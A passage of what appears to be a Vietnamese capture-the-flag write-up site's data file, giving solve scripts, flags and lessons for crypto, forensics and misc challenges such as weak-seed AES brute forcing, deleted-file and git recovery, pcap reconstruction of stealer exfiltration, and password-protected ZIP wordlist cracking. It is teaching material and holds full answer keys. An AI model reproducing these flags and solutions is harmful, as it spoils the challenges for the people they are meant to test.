                    "<code>key_gen.py</code> khởi tạo <code>random.Random(seed)</code> với seed nằm trong <code>range(256)</code> rồi lấy 32 byte làm key AES. Như vậy mọi key đều tái tạo được — chỉ việc thử hết 256 seed.",
                    "Mỗi dòng trong <code>intercepted.txt</code> là <code>iv || ciphertext</code> theo đúng code mã hoá: 16 byte đầu là IV, phần còn lại là AES-CBC.",
                ],
            },
            {
                "h": "Brute force 256 seed cho từng dòng",
                "body": [
                    ("code", "python", "import base64, random\nfrom Crypto.Cipher import AES\nfrom Crypto.Util.Padding import unpad\n\nlines = [l.strip() for l in open(\"intercepted.txt\") if l.strip()]\n\nfor idx, line in enumerate(lines, 1):\n    blob = base64.b64decode(line)\n    iv, ct = blob[:16], blob[16:]\n    for seed in range(256):\n        rng = random.Random(seed)\n        key = bytes(rng.randint(0, 255) for _ in range(32))\n        try:\n            pt = unpad(AES.new(key, AES.MODE_CBC, iv).decrypt(ct), 16)\n            text = pt.decode()\n        except Exception:\n            continue\n        if text.startswith(\"InIt{\"):\n            print(f\"line {idx} seed {seed}: {text}\")"),
                ],
            },
            {
                "h": "Chọn đáp án thật giữa ba kết quả",
                "body": [
                    "Cả ba dòng đều giải ra chuỗi dạng flag. Hai dòng tự nhận là đồ giả; dòng thứ hai (seed <code>201</code>) mô tả đúng lỗi vừa khai thác — key space quá nhỏ — nên là đáp án thật.",
                ],
            },
        ],
        "flag": "InIt{ps3ud0_r4nd0m_1s_n0t_r4nd0m_k3y_sp4c3_t00_sm4ll}",
        "lessons": [
            "<b>Seed nhỏ = key space nhỏ.</b> 256 khả năng thì brute force mất chưa tới một giây.",
            "<b>Đừng tin plaintext tự khai.</b> Nội dung nói “đây là thật/giả” không có giá trị; hãy chọn theo logic của lỗi.",
            "<b>Đọc code trước khi viết tool.</b> Chỉ cần biết thứ tự <code>iv + ciphertext</code> là tránh được hàng loạt lỗi giải mã.",
        ],
    },

    # ------------------------------------------------------------- Forensics
    {
        "slug": "deleted-evidence",
        "cat": "forensics",
        "title": "deleted evidence",
        "pts": 100,
        "solves": None,
        "author": "Kshitij Raj",
        "oneliner": "NTFS, file bị xoá, MFT record 75. icat rồi gunzip rồi ROT13.",
        "prompt": [
            "It started at 02:14 on a Sunday. Tanvoro Systems' monitoring lit up red — gigabytes of source code and unreleased product designs pouring out of a developer's workstation to an address nobody recognised. By the time the on-call analyst reached the floor and ripped out the network cable, the intruder had been inside for hours — and had spent the last of them calmly deleting files, trying to erase every trace of what they'd touched.",
            "We seized the drive before it could be wiped and imaged it. The suspect is certain the evidence is gone for good. But on a filesystem, Delete doesn't mean erased — it just means forgotten.",
            "Find what they tried to bury.",
        ],
        "prompt_fmt": "InIt{...}",
        "files": [{"file": "evidence.img", "display": "evidence.img", "note": "Ảnh đĩa 12 MB. Không cần mount; dùng bộ sleuthkit trực tiếp trên image."}],
        "steps": [
            {
                "h": "Tìm partition NTFS",
                "body": [
                    "Dùng <code>mmls</code> hoặc <code>fdisk -l</code> để xem layout. Volume NTFS bắt đầu ở sector <b>2048</b>, nên mọi lệnh sleuthkit cần <code>-o 2048</code>.",
                    ("code", "bash", "mmls evidence.img\n# NTFS volume bắt đầu tại sector 2048"),
                ],
            },
            {
                "h": "Liệt kê entry đã xoá",
                "body": [
                    ("code", "bash", "fls -o 2048 -r -d evidence.img"),
                    "Kết quả có <code>recovery_code.gz</code> là MFT record <b>75</b>. Đây là file bị xoá nhưng metadata còn nguyên trong MFT.",
                ],
            },
            {
                "h": "Trích xuất theo MFT record",
                "body": [
                    ("code", "bash", "icat -o 2048 evidence.img 75 > recovery_code.gz\ngunzip -c recovery_code.gz"),
                    "Nội dung sau khi gunzip là chuỗi đã ROT13. Áp ROT13 lần nữa để đọc flag.",
                    ("code", "python", "import codecs, gzip\n\ndata = gzip.decompress(open(\"recovery_code.gz\", \"rb\").read()).decode()\nprint(codecs.decode(data.strip(), \"rot_13\"))"),
                ],
            },
        ],
        "flag": "InIt{d3l3t3d_but_n0t_g0n3}",
        "lessons": [
            "<b>Xoá không phải mất.</b> NTFS giữ lại MFT record và cụm dữ liệu cho tới khi bị ghi đè.",
            "<b>Luôn xác định offset partition.</b> Thiếu <code>-o 2048</code> thì fls/icat trả về rỗng hoặc sai.",
            "<b>Dữ liệu phục hồi vẫn có thể bị bọc thêm lớp.</b> Ở đây là gzip + ROT13.",
        ],
    },
    {
        "slug": "locked-notes",
        "cat": "forensics",
        "title": "Locked Notes",
        "pts": 100,
        "solves": None,
        "author": "Kshitij Raj",
        "oneliner": "Note “locked” chỉ là cờ UI; body là BLOB gzip 45 byte, đọc thẳng từ SQLite.",
        "prompt": [
            "We pulled the app data from a suspect's Android phone during an investigation. The \"Secure Notes\" app looked locked on the device, but the data folder came off cleanly. We think they stashed something in there.",
            "Recover the hidden note.",
        ],
        "prompt_fmt": "InIt{...}",
        "files": [{"file": "securenotes_data.tar.gz", "display": "securenotes_data.tar.gz", "note": "App data Android: database, logcat và file cấu hình."}],
        "steps": [
            {
                "h": "Đọc logcat để biết note nào",
                "body": [
                    "Giải nén rồi xem log: ứng dụng ghi log khi mở note khoá, trỏ tới <code>_id = 4</code>. Đây là bước thu hẹp phạm vi trước khi mở database.",
                    ("code", "bash", "tar -xzf securenotes_data.tar.gz\nrg -n -i \"lock|note\" securenotes_data --glob '*.log' --glob '*.txt'"),
                ],
            },
            {
                "h": "Kiểm tra bản ghi trong SQLite",
                "body": [
                    ("code", "bash", "sqlite3 notes.db \"SELECT _id, title, is_locked, length(body), hex(substr(body,1,2)) FROM notes WHERE _id = 4;\""),
                    ("code", "text", "4|Recovery Code|1|45|1F8B"),
                    "<code>is_locked = 1</code> chỉ là cờ hiển thị. Hai byte đầu <code>1F 8B</code> là magic của Gzip — nội dung không hề bị mã hoá.",
                ],
            },
            {
                "h": "Đọc BLOB dưới dạng bytes",
                "body": [
                    "Phải đọc bằng Python (hoặc <code>writefile</code> của sqlite) để tránh hỏng dữ liệu nhị phân; đừng copy-paste từ terminal.",
                    ("code", "python", "import sqlite3, gzip\n\ndb = sqlite3.connect(\"notes.db\")\nbody = db.execute(\"SELECT body FROM notes WHERE _id=4 AND is_locked=1\").fetchone()[0]\nassert body[:2] == b\"\\x1f\\x8b\"\nprint(gzip.decompress(body).decode())"),
                ],
            },
        ],
        "flag": "InIt{s3cur3_n0t3s_n0t_s0_s3cur3}",
        "lessons": [
            "<b>“Locked” là trạng thái UI, không phải crypto.</b> Kiểm tra magic bytes trước khi giả định phải giải mã.",
            "<b>BLOB phải đọc dạng binary.</b> Chuyển qua text sẽ mất byte và gzip sẽ lỗi.",
            "<b>Logcat là bản đồ.</b> Nó thường chỉ thẳng record cần xem, tiết kiệm thời gian duyệt cả DB.",
        ],
    },
    {
        "slug": "ec2-dropper",
        "cat": "forensics",
        "title": "ec2-dropper",
        "pts": 200,
        "solves": None,
        "author": "Kshitij Raj",
        "oneliner": "Vault AES-CBC với key = SHA-256(\"s4lt_\" + instance-id), và instance-id nằm trong cloud-init log.",
        "prompt": [
            "An EC2 instance in our web tier was found running an unauthorised scheduled script, /opt/agent/vault.py, installed right after an SSH login from an address nobody recognised. The script keeps its configuration in an encrypted vault — and the key isn't stored on disk. It's derived at runtime from the instance's own identity.",
            "We pulled the script, the vault, and the host logs. Review the code, work out how the vault is keyed, and recover the operator's configuration note.",
        ],
        "prompt_fmt": "InIt{...}",
        "files": [{"file": "incident_ec2.zip", "display": "incident_ec2.zip", "note": "Gồm <code>vault.py</code>, <code>vault.bin</code>, <code>cloud-init-output.log</code>, crontab và syslog."}],
        "steps": [
            {
                "h": "Đọc vault.py để biết cách dẫn key",
                "body": [
                    "Script đọc instance identity từ IMDS, rồi tính <code>sha256(\"s4lt_\" + instance_id)</code> làm key AES. Không có key nào trên đĩa — nhưng instance-id là dữ liệu công khai trong log.",
                ],
            },
            {
                "h": "Lấy instance id từ cloud-init",
                "body": [
                    ("code", "bash", "grep -R \"i-\" incident_ec2/artifacts/cloud-init-output.log"),
                    "Ví dụ instance id thu được: <code>i-0a1b2c3d4e5f67890</code>. Đối chiếu với syslog/crontab để chắc đây đúng là host bị nhiễm.",
                ],
            },
            {
                "h": "Giải vault",
                "body": [
                    "File <code>vault.bin</code> có 128 byte: 16 byte IV + ciphertext AES-CBC. Giải mã rồi đọc <code>operator_note</code> trong JSON.",
                    ("code", "python", "import hashlib, json\nfrom pathlib import Path\nfrom Crypto.Cipher import AES\nfrom Crypto.Util.Padding import unpad\n\ninstance_id = \"i-0a1b2c3d4e5f67890\"\nkey = hashlib.sha256((\"s4lt_\" + instance_id).encode()).digest()\n\nblob = Path(\"vault.bin\").read_bytes()\niv, ciphertext = blob[:16], blob[16:]\nplain = unpad(AES.new(key, AES.MODE_CBC, iv).decrypt(ciphertext), 16)\nprint(json.loads(plain)[\"operator_note\"])"),
                ],
            },
        ],
        "flag": "InIt{imds_k3y3d_s3cr3t_v4ult}",
        "lessons": [
            "<b>Key dẫn từ danh tính instance không phải bí mật.</b> Ai đọc được log/IMDS là dựng lại được key.",
            "<b>Log là nguồn dữ liệu forensics quan trọng nhất.</b> cloud-init, syslog, crontab kể lại toàn bộ sự kiện.",
            "<b>Luôn tách IV khỏi ciphertext</b> khi gặp định dạng <code>iv || ct</code>.",
        ],
    },
    {
        "slug": "keychain-crumbs",
        "cat": "forensics",
        "title": "keychain-crumbs",
        "pts": 200,
        "solves": None,
        "author": "Kshitij Raj",
        "oneliner": "58 mảnh ZIP gửi qua HTTP POST dạng JSON; ghép theo id, base64, giải nén, tìm backup-key.",
        "prompt": [
            "Marcus Reid, a senior developer at Tanvoro Systems — a studio that builds macOS and iOS software — installed a \"cracked\" copy of a paid productivity app from an unofficial mirror after his trial expired. Minutes later his MacBook began reaching out to an unfamiliar host posing as an Apple iCloud service. Our network sensor flagged the anomaly and captured full traffic before the workstation could be isolated.",
            "Triage confirmed an information-stealer had swept Marcus's home directory — browser credentials, his login Keychain, and system data — and shipped it to an attacker-controlled server. Stakeholders need to know exactly what left the network. Threat intel believes the operators were careless: they tunnelled everything over plaintext HTTP, and one stolen item appears to carry a secret the attacker meant to keep hidden.",
            "You have one artifact — the packet capture from the incident. Reconstruct what the stealer exfiltrated, profile the compromised host, and recover the secret the attackers accidentally leaked in the clear.",
        ],
        "prompt_fmt": "InIt{...}",
        "files": [{"file": "capture.zip", "display": "capture.zip", "note": "Chứa <code>capture.pcap</code> (~78 KB)."}],
        "steps": [
            {
                "h": "Lọc HTTP POST — toàn bộ là plaintext",
                "body": [
                    "Đề nói rõ “tunnelled everything over plaintext HTTP”. Trong Wireshark dùng filter <code>http.request.method == \"POST\"</code>, thấy các request tới <code>update.icloud-sync.cc/api/collect</code>, body JSON có hai trường <code>id</code> và <code>part</code>.",
                    ("code", "bash", "tshark -r capture.pcap -Y 'http.request.method == \"POST\"' -T fields -e http.file_data > bodies.hex"),
                ],
            },
            {
                "h": "Ghép 58 mảnh theo id",
                "body": [
                    "Các mảnh được đánh số 0–57 và gửi xáo trộn. Nối đúng thứ tự rồi base64-decode sẽ ra ZIP (bắt đầu bằng <code>PK</code>).",
                    ("code", "python", "import base64, json\nfrom pathlib import Path\n\nparts = {}\nfor line in Path(\"bodies.hex\").read_text().splitlines():\n    if not line.strip():\n        continue\n    body = bytes.fromhex(line.strip().replace(\":\", \"\"))\n    obj = json.loads(body)\n    idx = int(obj[\"id\"])\n    if idx in parts:\n        assert parts[idx] == obj[\"part\"]\n    parts[idx] = obj[\"part\"]\n\nassert sorted(parts) == list(range(58))\nblob = base64.b64decode(\"\".join(parts[i] for i in range(58)), validate=True)\nassert blob.startswith(b\"PK\")\nPath(\"recovered.zip\").write_bytes(blob)\nprint(\"recovered.zip\", len(blob), \"bytes\")"),
                ],
            },
            {
                "h": "Tìm secret trong Keychain dump",
                "body": [
                    ("code", "bash", "unzip -o recovered.zip -d recovered\nrg -n -C 3 'backup-key' recovered/exfil/Library/Keychains/keychain_dump.txt"),
                    "Giá trị của <code>backup-key</code> là base64; decode là ra flag. Đây là “secret the attacker meant to keep hidden” — họ quên rằng nó đi qua HTTP không mã hoá.",
                ],
            },
        ],
        "flag": "InIt{k3ych4in_crumbs_l34k3d_0v3r_pl41n_http}",
        "lessons": [
            "<b>HTTP là văn bản.</b> Exfil qua plaintext HTTP thì mọi thứ — kể cả ZIP — đều đọc được.",
            "<b>Chunking không phải bảo vệ.</b> Chia nhỏ và xáo thứ tự chỉ là obfuscation; id trong JSON tự sắp lại.",
            "<b>Kiểm tra magic bytes sau khi decode</b> để chắc thứ tự ghép đúng (<code>PK</code> cho ZIP).",
        ],
    },
    {
        "slug": "leaky-history",
        "cat": "forensics",
        "title": "leaky history",
        "pts": 200,
        "solves": None,
        "author": "Kshitij Raj",
        "oneliner": "git log sạch, nhưng ORIG_HEAD và git fsck vẫn giữ commit chứa secrets.env.",
        "prompt": [
            "A developer on the Tanvoro deploy team realised they'd committed a secrets file to the tanvoro-deploy repo. In a panic they \"cleaned it up\" — dropped the commit, scrubbed their tracks. The repo looks spotless now: git log shows nothing out of place.",
            "We recovered a copy of the repository. The secret isn't in the history anymore… but git rarely throws anything away. Get it back.",
        ],
        "prompt_fmt": "InIt{...}",
        "files": [{"file": "repo.tar.gz", "display": "repo.tar.gz", "note": "Bản sao repo, gồm cả thư mục <code>.git</code>."}],
        "steps": [
            {
                "h": "Kiểm tra ref còn sót",
                "body": [
                    "Giải nén rồi xem <code>.git</code>. <code>git log</code> sạch, nhưng <code>ORIG_HEAD</code> vẫn trỏ tới commit vừa bị drop.",
                    ("code", "bash", "tar -xzf repo.tar.gz\ncd tanvoro-deploy\ngit log --oneline --all\ncat .git/ORIG_HEAD\ngit show --stat $(cat .git/ORIG_HEAD)"),
                ],
            },
            {
                "h": "Đọc blob của secrets.env",
                "body": [
                    ("code", "bash", "git ls-tree -r $(cat .git/ORIG_HEAD)\ngit cat-file -p <blob-id>"),
                    ("code", "text", "DEPLOY_TOKEN=InIt{d4ngl1ng_c0mm1t_l34k}"),
                ],
            },
            {
                "h": "Đường dự phòng: git fsck",
                "body": [
                    "Nếu <code>ORIG_HEAD</code> không còn, các object mồ côi vẫn nằm trong <code>.git/objects</code> và <code>git fsck</code> sẽ tìm ra.",
                    ("code", "python", "import re, subprocess\n\ndef git(*args):\n    return subprocess.check_output([\"git\", *args])\n\nfsck = git(\"fsck\", \"--full\", \"--unreachable\", \"--no-reflogs\")\nfor commit in re.findall(rb\"unreachable commit ([0-9a-f]{40})\", fsck):\n    for entry in git(\"ls-tree\", \"-rz\", commit.decode()).split(b\"\\0\"):\n        if not entry:\n            continue\n        meta, path = entry.split(b\"\\t\", 1)\n        _, kind, oid = meta.split()\n        if kind == b\"blob\":\n            content = git(\"cat-file\", \"blob\", oid.decode())\n            for flag in re.findall(rb\"InIt\\{[^{}]+\\}\", content):\n                print(path.decode(), flag.decode())"),
                ],
            },
        ],
        "flag": "InIt{d4ngl1ng_c0mm1t_l34k}",
        "lessons": [
            "<b>Xoá commit không xoá object.</b> Cho tới khi gc chạy, blob vẫn nằm trong <code>.git/objects</code>.",
            "<b>Đừng chỉ xem <code>git log</code>.</b> Ref như ORIG_HEAD, FETCH_HEAD, reflog thường giữ lịch sử “đã xoá”.",
            "<b>git fsck --unreachable</b> là lệnh mặc định cho mọi bài git forensics.",
        ],
    },

    # ------------------------------------------------------------------ Misc
    {
        "slug": "beepy",
        "cat": "misc",
        "title": "Beepy",
        "pts": 100,
        "solves": None,
        "author": "Abdullah Hamdan",
        "oneliner": "Tiếng bíp đổi độ dài chứ không đổi cao độ — Morse.",
        "prompt": [
            "What is this weird beep beeeeeep sound?",
            "Wrap the answer in InIt{A11_CAP5}",
        ],
        "prompt_fmt": "InIt{A11_CAP5}",
        "files": [{"file": "audio.wav", "display": "audio.wav", "note": "Bản ghi 145 KB, một tông, độ dài thay đổi."}],
        "steps": [
            {
                "h": "Nghe và nhận dạng",
                "body": [
                    "Âm thanh giữ nguyên một cao độ, chỉ đổi <b>độ dài</b> giữa các tiếng bíp — đặc trưng của Morse. Không có tín hiệu DTMF, không có phổ ẩn.",
                ],
            },
            {
                "h": "Decode",
                "body": [
                    "Đưa <code>audio.wav</code> vào một Morse audio decoder quen dùng, để sensitivity mặc định (~40%). Kết quả: <code>B33PY_M0RS3_1S_C00L</code>.",
                    "Đề yêu cầu wrap theo <code>InIt{A11_CAP5}</code> nên giữ nguyên chữ hoa và các chữ số leet.",
                ],
            },
        ],
        "flag": "InIt{B33PY_M0RS3_1S_C00L}",
        "lessons": [
            "<b>Morse nằm ở thời lượng, không phải tần số.</b> Một tông duy nhất là dấu hiệu rõ.",
            "<b>Đọc kỹ format trong đề.</b> <code>InIt{A11_CAP5}</code> nhắc bạn giữ nguyên chữ hoa.",
        ],
    },
    {
        "slug": "weird-sound",
        "cat": "misc",
        "title": "Weird Sound",
        "pts": 100,
        "solves": None,
        "author": "Abdullah Hamdan",
        "oneliner": "Bảy làn tần số bật/tắt theo nhịp 0,05 s: đó là font điểm 7×5 vẽ thành ảnh.",
        "prompt": [
            "Every heard of spectrum analyzer?",
            "Wrap the answer in InIt{}",
        ],
        "prompt_fmt": "InIt{}",
        "files": [{"file": "ws_audio.wav", "display": "ws_audio.wav", "note": "File WAV ~675 KB."}],
        "steps": [
            {
                "h": "Nhìn phổ, đếm làn",
                "body": [
                    "Mở spectrogram sẽ thấy đúng <b>bảy</b> làn tần số cố định, mỗi làn bật/tắt theo thời gian — không phải chữ Morse, không phải DTMF.",
                    "Khoảng thời gian hoạt động chia hết thành các ô 0,05 s; nhóm thành 22 ký tự rộng 5 cột, cách nhau 1 cột.",
                ],
            },
            {
                "h": "Lấy mẫu và dựng ma trận nhị phân",
                "body": [
                    ("code", "python", "import numpy as np\nimport matplotlib.pyplot as plt\nfrom scipy.io import wavfile\nfrom scipy.signal import spectrogram\n\nrate, audio = wavfile.read(\"ws_audio.wav\")\nif audio.ndim > 1:\n    audio = audio.mean(axis=1)\n\nf, t, sxx = spectrogram(audio, rate, nperseg=1024, noverlap=768)\n\n# bảy làn tần số: lấy theo đỉnh năng lượng trong dải 300-3000 Hz\nbands = np.linspace(400, 2600, 7)\nenergies = np.array([sxx[np.abs(f - b).argmin()] for b in bands])\n\nstart, stop = 0, energies.shape[1]\nsample_times = np.arange(t[0], t[-1], 0.05)\nidx = np.abs(t[:, None] - sample_times[None, :]).argmin(axis=0)\nsampled = energies[:, idx]\n\nbits = sampled > sampled.mean(axis=1, keepdims=True)\nmatrix = bits[::-1]\n\nplt.figure(figsize=(16, 2.5))\nplt.imshow(matrix, cmap=\"gray_r\", interpolation=\"nearest\", aspect=\"equal\")\nplt.axis(\"off\")\nplt.savefig(\"decoded-matrix.png\", bbox_inches=\"tight\", pad_inches=0, dpi=200)"),
                    "Mở <code>decoded-matrix.png</code>: các ô đen tạo thành chữ đọc được. Vì font là 5×7, phải chỉnh ngưỡng theo từng làn (mỗi làn có mức nền khác nhau) thì chữ mới sắc.",
                ],
            },
            {
                "h": "Đọc kết quả",
                "body": [
                    "Ảnh cuối cho chuỗi <code>W0ah_Y0u_S33_M3!</code>. Đây là lý do đề hỏi “heard of spectrum analyzer?” — không cần nghe, chỉ cần nhìn.",
                ],
            },
        ],
        "flag": "InIt{W0ah_Y0u_S33_M3!}",
        "lessons": [
            "<b>Spectrogram biến âm thanh thành ảnh.</b> Nhiều bài misc chỉ cần nhìn phổ là xong.",
            "<b>Đếm cấu trúc trước khi code.</b> 7 làn × nhịp 0,05 s = font 5×7; biết trước sẽ chọn đúng tham số.",
            "<b>Ngưỡng phải theo từng làn.</b> Dùng một ngưỡng chung thường ra ảnh nhoè.",
        ],
    },
    {
        "slug": "hidden-giveaway",
        "cat": "misc",
        "title": "hidden giveaway",
        "pts": 100,
        "solves": None,
        "author": "pri4cy",
        "oneliner": "QR trên bản đồ thiếu góc; hint của BTC dẫn tới một trang chứa Base64.",
        "prompt": [
            "Planning a trip across India? This tourist map might have something extra hidden in plain sight.",
            "Take a closer look at the image and uncover what it has to offer.",
        ],
        "prompt_fmt": "InIt{...}",
        "files": [{"file": "india_tourist_map.png", "display": "india_tourist_map.png", "note": "Ảnh PNG ~1,1 MB."}],
        "steps": [
            {
                "h": "Thử hướng “thuần ảnh” trước",
                "body": [
                    "Ảnh có một QR nhưng bị thiếu/che góc nên không scan được. Kiểm tra các kênh màu, LSB, và strings trong PNG đều không ra gì — lớp ẩn không nằm trong pixel.",
                ],
            },
            {
                "h": "Theo hint của BTC",
                "body": [
                    "Hint trên Discord của giải dẫn tới <code>ctf.pir4cy.com/giveaway</code>. Trang này trả về một chuỗi Base64.",
                    ("code", "bash", "curl -s https://ctf.pir4cy.com/giveaway"),
                    "Decode chuỗi, xoá dấu <code>{</code> thừa ở đầu và newline ở cuối để về đúng format <code>InIt{...}</code>.",
                ],
            },
            {
                "h": "Chuẩn hoá kết quả",
                "body": [
                    ("code", "python", "import base64, re\n\nraw = \"<chuỗi_base64_lấy_từ_trang>\"\ntext = base64.b64decode(raw).decode().strip()\nmatch = re.search(r\"InIt\\{[^{}]*\\}\", text)\nprint(match.group(0) if match else repr(text))"),
                ],
            },
        ],
        "flag": "InIt{h1d1ng_1n_b1ue_l1gh7}",
        "lessons": [
            "<b>Hint của BTC là một phần của đề.</b> Khi ảnh “gần như” đủ nhưng không đủ, hãy đọc hint.",
            "<b>Kiểm tra cả kênh màu trước khi bỏ.</b> “Blue light” trong flag nhắc rằng đã có người thử đúng hướng nhưng sai lớp.",
            "<b>Chuẩn hoá chuỗi decode</b> (bỏ brace thừa, newline) trước khi kết luận format sai.",
        ],
    },
    {
        "slug": "camera-lost-found",
        "cat": "misc",
        "title": "Camera Lost & Found",
        "pts": 100,
        "solves": None,
        "author": "pri4cy",
        "oneliner": "42 ảnh, một ảnh có ImageDescription là URL; mở URL rồi base64-decode.",
        "prompt": [
            "A digital camera was found abandoned, containing several photographs from what appears to be an ordinary trip.",
            "The owner is nowhere to be found, but perhaps they left something behind in one of these pictures.",
            "Can you investigate the images and recover what was hidden?",
            "Password - camera-found",
        ],
        "prompt_fmt": "InIt{...}",
        "files": [{"file": "2026-india-trip.7z", "display": "2026-india-trip.7z", "note": "Archive ~80 MB, mật khẩu <code>camera-found</code>. Nên giải nén một lần rồi mới chạy exiftool."}],
        "steps": [
            {
                "h": "Giải nén",
                "body": [
                    ("code", "bash", "7z x 2026-india-trip.7z -pcamera-found -o2026-india-trip"),
                    "Bên trong là 42 ảnh JPEG của một chuyến đi Ấn Độ. Tên file đánh số kiểu <code>IMG_xx.jpg</code>.",
                ],
            },
            {
                "h": "So sánh ImageDescription của mọi ảnh",
                "body": [
                    ("code", "bash", "exiftool -r -ImageDescription -FileName 2026-india-trip"),
                    "41 ảnh có description rỗng hoặc vô nghĩa; duy nhất <code>IMG_38.jpg</code> có một URL. Đây là “something they left behind”.",
                ],
            },
            {
                "h": "Mở URL và decode",
                "body": [
                    "Trang đích hiển thị <code>SW5JdHtoMWQxbmdfMW5fbTN0YWQ0dDR9Cg==</code>. Base64-decode (và strip newline) là ra flag.",
                    ("code", "bash", "python -c \"import base64; print(base64.b64decode('SW5JdHtoMWQxbmdfMW5fbTN0YWQ0dDR9Cg==').decode().strip())\""),
                ],
            },
        ],
        "flag": "InIt{h1d1ng_1n_m3tad4t4}",
        "lessons": [
            "<b>EXIF là nơi giấu kinh điển.</b> <code>exiftool -a -G1</code> trên toàn bộ ảnh là bước đầu bắt buộc.",
            "<b>Outlier là manh mối.</b> 41 ảnh giống nhau, 1 ảnh khác — chính là ảnh cần xem.",
            "<b>Dấu vết có thể ở ngoài ảnh.</b> URL trong metadata dẫn sang một trang khác, nơi flag thật nằm.",
        ],
    },
    {
        "slug": "the-last-announcement",
        "cat": "misc",
        "title": "The Last Announcement",
        "pts": 200,
        "solves": None,
        "author": "pri4cy",
        "oneliner": "Không phải LSB, không phải stereo trick — chữ nằm trong spectrogram đoạn 2,5–17,4 s.",
        "prompt": [
            "An Indian Railways announcement recording appears to have been tampered with. Something seems off, but the announcement itself offers no obvious answers.",
            "Investigate the recording and uncover what someone tried to hide.",
        ],
        "prompt_fmt": "InIt{...}",
        "files": [{"file": "Train_Announcement.wav", "display": "Train_Announcement.wav", "note": "WAV ~3,3 MB, có vẻ stereo."}],
        "steps": [
            {
                "h": "Loại các hướng sai nhanh",
                "body": [
                    "Kiểm tra header: PCM bình thường, độ dài khớp với nội dung. Trừ hai kênh cho nhau không ra chữ, LSB cũng trống. Nếu chỉ nghe bằng tai sẽ không phát hiện gì.",
                ],
            },
            {
                "h": "Vẽ spectrogram và zoom",
                "body": [
                    ("code", "python", "import numpy as np, matplotlib.pyplot as plt\nfrom scipy.io import wavfile\nfrom scipy.signal import spectrogram\n\nrate, audio = wavfile.read(\"Train_Announcement.wav\")\nif audio.ndim > 1:\n    audio = audio[:, 0]\n\nf, t, sxx = spectrogram(audio, rate, nperseg=2048, noverlap=1536)\nplt.figure(figsize=(18, 7))\nplt.pcolormesh(t, f, 10 * np.log10(sxx + 1e-12), shading=\"auto\", cmap=\"magma\")\nplt.ylim(4500, 21000)\nplt.xlim(2.5, 17.4)\nplt.xlabel(\"time (s)\"); plt.ylabel(\"Hz\")\nplt.savefig(\"hidden_text_spectrogram.png\", dpi=200, bbox_inches=\"tight\")"),
                    "Chữ hiện rõ khi cắt đúng cửa sổ <b>2,5–17,4 s</b> và dải <b>4,5–21 kHz</b> — vùng tai người nghe kém nhưng vẫn nằm trong Nyquist của file.",
                ],
            },
            {
                "h": "Đọc chữ",
                "body": [
                    "Ảnh phổ cho chuỗi <code>h1d1ng_f1l3s_1n_4ud10</code>. Đây là toàn bộ nội dung bị “giấu” — phần announcement chỉ là vỏ.",
                ],
            },
        ],
        "flag": "InIt{h1d1ng_f1l3s_1n_4ud10}",
        "lessons": [
            "<b>Spectrogram trước, LSB sau.</b> Với audio có giọng nói, chữ ẩn thường ở tần số cao chứ không ở bit thấp.",
            "<b>Đừng bỏ qua dải trên 16 kHz.</b> Nhiều người chỉ nhìn 0–8 kHz và kết luận “không có gì”.",
            "<b>Cắt đúng cửa sổ thời gian</b> giúp chữ hiện rõ thay vì bị nén thành vệt.",
        ],
    },
    {
        "slug": "the-trolls-ticket",
        "cat": "misc",
        "title": "The Troll’s Ticket",
        "pts": 200,
        "solves": None,
        "author": "pri4cy",
        "oneliner": "PDF thực chất là ZIP, bốn chặng Delhi → Mumbai → Chennai → Kolkata, mỗi ảnh giấu archive tiếp theo.",
        "prompt": [
            "Congratulations on winning the Indian Railways Golden Diamond Tour!",
            "Unfortunately, someone has tampered with your ticket. Your journey passes through Delhi, Mumbai, Chennai, and Kolkata, but the files may not be what they appear to be.",
            "Follow the trail, recover your ticket, and claim your prize.",
        ],
        "prompt_fmt": "InIt{...}",
        "files": [{"file": "challenge_1.zip", "display": "challenge_1.zip", "note": "Gồm <code>IRCTC_Tatkal_Hack.pdf</code>, <code>outer_wordlist.txt</code> và <code>README.txt</code>."}],
        "steps": [
            {
                "h": "File “PDF” thật ra là ZIP",
                "body": [
                    "Kiểm tra magic bytes: <code>IRCTC_Tatkal_Hack.pdf</code> mở đầu bằng <code>PK</code>, không phải <code>%PDF</code>. Đổi đuôi thành .zip hoặc mở trực tiếp bằng Python.",
                    "Archive được bảo vệ bằng mật khẩu. Dùng <code>outer_wordlist.txt</code> để thử: candidate thứ <b>62.868</b> là <code>railwaystationroyaljourney</code>. Giải nén ra <code>README.txt</code>, <code>delhi.jpg</code>, <code>delhi_wordlist.txt</code>.",
                    ("code", "python", "import zipfile\n\nwith zipfile.ZipFile(\"IRCTC_Tatkal_Hack.pdf\") as zf:\n    for i, pw in enumerate(open(\"outer_wordlist.txt\", encoding=\"utf-8\", errors=\"ignore\"), 1):\n        try:\n            zf.extractall(\"stage0\", pwd=pw.strip().encode())\n            print(\"password:\", pw.strip(), \"at\", i)\n            break\n        except Exception:\n            pass"),
                ],
            },
            {
                "h": "Bốn chặng, bốn wordlist",
                "body": [
                    "Mỗi ảnh thành phố là một JPEG có ZIP/DATA nối phía sau. Wordlist đi kèm mở được archive đó, và archive chứa ảnh thành phố tiếp theo:",
                    ("raw", """<div class="table-wrap"><table><thead><tr><th>Ảnh</th><th>Wordlist</th><th>Mật khẩu</th><th>Ra được</th></tr></thead><tbody>
<tr><td class="num">delhi.jpg</td><td class="num">delhi_wordlist.txt</td><td><code>cholebhature</code></td><td>mumbai.jpg</td></tr>
<tr><td class="num">mumbai.jpg</td><td class="num">mumbai_wordlist.txt</td><td><code>vada_pav</code></td><td>chennai.jpg</td></tr>
<tr><td class="num">chennai.jpg</td><td class="num">chennai_wordlist.txt</td><td><code>mylapore</code></td><td>kolkata.jpg</td></tr>
</tbody></table></div>"""),
                    "File <code>mumbai.txt</code> nhắc “look for data beyond its visible contents” — tức là tìm phần nối sau <code>FFD9</code> (kết thúc JPEG).",
                    ("code", "python", "from pathlib import Path\n\nfor name in [\"delhi.jpg\", \"mumbai.jpg\", \"chennai.jpg\"]:\n    data = Path(name).read_bytes()\n    end = data.rindex(b\"\\xFF\\xD9\") + 2\n    tail = data[end:]\n    Path(name + \".bin\").write_bytes(tail)\n    print(name, \"tail\", len(tail), tail[:4])"),
                ],
            },
            {
                "h": "Chặng cuối: PDF nối sau ảnh Kolkata",
                "body": [
                    "Lần này phần nối không phải ZIP mà là một PDF mã hoá, bắt đầu từ <code>%PDF</code>.",
                    ("code", "python", "from pathlib import Path\n\ndata = Path(\"kolkata.jpg\").read_bytes()\nPath(\"kolkata.pdf\").write_bytes(data[data.index(b\"%PDF\"):])"),
